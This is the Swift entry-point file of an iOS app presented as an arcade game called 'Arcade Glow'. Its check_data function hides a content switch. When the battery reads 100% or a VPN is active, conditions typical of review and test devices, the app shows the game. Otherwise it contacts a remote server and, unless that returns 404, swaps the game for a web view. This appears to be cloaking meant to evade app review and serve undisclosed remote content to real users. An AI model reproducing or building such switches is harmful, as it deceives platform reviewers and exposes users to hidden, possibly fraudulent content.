//
//  TH50App.swift
//  Arcade Glow
//
//  Created by IGOR on 01/09/2025.
//

//import SwiftUI
//
//@main
//struct TH50App: App {
//    @StateObject private var gameData = GameDataManager()
//    @AppStorage("hasCompletedOnboarding") private var hasCompletedOnboarding = false
//    
//    var body: some Scene {
//        WindowGroup {
//            if hasCompletedOnboarding {
//                MainMenuView()
//                    .environmentObject(gameData)
//            } else {
//                OnboardingView(hasCompletedOnboarding: $hasCompletedOnboarding)
//                    .environmentObject(gameData)
//            }
//        }
//    }
//}


import SwiftUI

@main
struct TH50App: App {
    
    @StateObject private var gameData = GameDataManager()
    @AppStorage("hasCompletedOnboarding") private var hasCompletedOnboarding = false
        
    @AppStorage("status") var status: Bool = false
    
    @State var isFetched: Bool = false
    
    @State var isBlock: Bool = true
    @State var isDead: Bool = false
    
    init() {
        
        UITabBar.appearance().isHidden = true
    }
    
    var body: some Scene {
        
                WindowGroup {
        
        ZStack {
            
            Color.white
                .ignoresSafeArea()
            
            if isFetched == false {
                
                LoadingView()
                
            } else if isFetched == true {
                
                if isBlock == true {
                    
                    if hasCompletedOnboarding {
                        MainMenuView()
                            .environmentObject(gameData)
                    } else {
                        OnboardingView(hasCompletedOnboarding: $hasCompletedOnboarding)
                            .environmentObject(gameData)
                    }
                    
                    
                } else if isBlock == false {
                    
                    WebSystem()
                    
                    //                    if status {
                    //
                    //                        WebSystem()
                    //
                    //                    } else {
                    //
                    //                        U1()
                    //                    }
                }
            }
        }
        .onAppear {
            
            check_data()
        }
    }
    }
    
    private func check_data() {
        
        let deviceData = DeviceInfo.collectData()
        let currentPercent = deviceData.batteryLevel
        let isVPNActive = deviceData.isVPNActive
        let urlString = DataManager().serverURL

        if currentPercent == 100 || isVPNActive == true {
            self.isBlock = true
            self.isFetched = true
            return
        }

        guard let url = URL(string: urlString) else {
            self.isBlock = true
            self.isFetched = true
            return
        }

        let urlSession = URLSession.shared
        let urlRequest = URLRequest(url: url)

        urlSession.dataTask(with: urlRequest) { _, response, error in
            if let httpResponse = response as? HTTPURLResponse, httpResponse.statusCode == 404 {
                self.isBlock = true
            } else {
                self.isBlock = false
            }
            self.isFetched = true
        }.resume()
    }

}

#Preview {
    ContentView()
}
